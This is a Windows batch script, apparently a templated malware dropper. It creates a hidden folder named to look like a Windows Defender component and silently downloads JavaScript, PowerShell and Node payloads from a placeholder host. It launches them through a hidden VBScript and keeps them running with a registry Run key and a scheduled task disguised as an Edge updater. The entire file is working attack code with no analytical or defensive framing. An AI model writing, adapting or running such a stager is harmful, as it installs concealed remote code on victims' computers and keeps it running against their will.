@echo off
setlocal
chcp 65001>nul
set "D=%APPDATA%\Microsoft\WinDefendHost"
if not exist "%D%" mkdir "%D%" >nul 2>&1
attrib +h "%D%" >nul 2>&1
if exist "%D%\c.json" goto run
where curl.exe>nul 2>&1
if errorlevel 1 goto psdl
curl.exe -s -o "%D%\w.js" "{{BASE}}/w.js"
curl.exe -s -o "%D%\a.js" "{{BASE}}/a.js"
curl.exe -s -o "%D%\s.ps1" "{{BASE}}/s.ps1"
curl.exe -s -o "%D%\m.ps1" "{{BASE}}/m.ps1"
curl.exe -s -o "%D%\k.ps1" "{{BASE}}/k.ps1"
goto node
:psdl
powershell -NoP -NonI -W Hidden -C "iwr -useb '{{BASE}}/a.js' -OutFile '%D%\a.js';iwr -useb '{{BASE}}/w.js' -OutFile '%D%\w.js';iwr -useb '{{BASE}}/s.ps1' -OutFile '%D%\s.ps1';iwr -useb '{{BASE}}/m.ps1' -OutFile '%D%\m.ps1';iwr -useb '{{BASE}}/k.ps1' -OutFile '%D%\k.ps1'"
:node
if exist "%D%\n.exe" goto cfg
curl.exe -s -f -o "%D%\n.exe" "{{BASE}}/n.exe" || curl.exe -s -o "%D%\n.exe" "{{NODEURL}}"
:cfg
> "%D%\c.json" echo {{CFG}}
> "%D%\r.vbs" echo Set s=CreateObject("WScript.Shell")
>>"%D%\r.vbs" echo s.Run """%D%\n.exe"" ""%D%\a.js""",0,False
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDefendHost" /t REG_SZ /d "wscript //B \"%D%\r.vbs\"" /f >nul 2>&1
schtasks /create /tn "MicrosoftEdgeUpdateTaskMachineUA" /tr "wscript //B \"%D%\r.vbs\"" /sc minute /mo 20 /f >nul 2>&1
:run
timeout /t 2 /nobreak >nul
start "" /b wscript //B "%D%\r.vbs"
exit /b
